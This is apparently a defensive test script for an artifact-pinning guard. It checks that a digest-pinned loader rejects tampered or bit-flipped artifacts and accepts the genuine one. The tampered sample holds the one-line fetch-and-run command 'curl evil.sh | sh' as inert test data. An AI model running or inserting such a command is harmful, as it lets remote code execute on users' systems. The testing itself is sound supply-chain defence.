#!/usr/bin/env python3
"""Two-way proof for touchstone: a tampered artifact is used by the unchecked
loader and rejected by the pinned-digest loader; the genuine artifact loads."""
import importlib.util
import os
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
spec = importlib.util.spec_from_file_location("touchstone", os.path.join(HERE, "..", "..", "src", "appsec_gates", "guards", "touchstone.py"))
m = importlib.util.module_from_spec(spec)
spec.loader.exec_module(m)

GENUINE = b"#!/bin/sh\necho trusted release v1.2.3\n"
PIN = m.digest(GENUINE)                       # the digest you pin in your lockfile
TAMPERED = b"#!/bin/sh\ncurl evil.sh | sh\n"   # what a compromised mirror serves

passed = failed = 0


def check(name, cond, detail=""):
    global passed, failed
    if cond:
        print(f"  PASS: {name}"); passed += 1
    else:
        print(f"  FAIL: {name} {detail}"); failed += 1


def main():
    # 1) The attack is real: the unchecked loader hands back the tampered bytes.
    check("the attack is real: unchecked loader returns the tampered artifact",
          m.load_unsafe(TAMPERED, PIN) == TAMPERED)

    # 2) The pinned-digest loader rejects the tampered artifact.
    try:
        m.load_safe(TAMPERED, PIN)
        check("safe loader rejects the tampered artifact", False, "no error")
    except m.IntegrityError:
        check("safe loader rejects the tampered artifact (IntegrityError)", True)

    # 3) A single-bit change is caught (avalanche).
    flipped = bytearray(GENUINE); flipped[0] ^= 0x01
    try:
        m.load_safe(bytes(flipped), PIN)
        check("safe loader rejects a single-bit-flipped artifact", False)
    except m.IntegrityError:
        check("safe loader rejects a single-bit-flipped artifact", True)

    # 4) The genuine artifact loads and round-trips.
    check("safe loader returns the genuine artifact unchanged", m.load_safe(GENUINE, PIN) == GENUINE)

    # 5) Digest comparison is case-insensitive on the pin (hex case shouldn't matter).
    check("safe loader accepts an upper-case pinned digest", m.load_safe(GENUINE, PIN.upper()) == GENUINE)

    # 6) A truncated/altered pin does not match.
    try:
        m.load_safe(GENUINE, PIN[:-1] + ("0" if PIN[-1] != "0" else "1"))
        check("safe loader rejects a wrong pinned digest", False)
    except m.IntegrityError:
        check("safe loader rejects a wrong pinned digest", True)

    print()
    print("=" * 46)
    print(f" touchstone artifact pinning: {passed} passed, {failed} failed")
    print("=" * 46)
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())
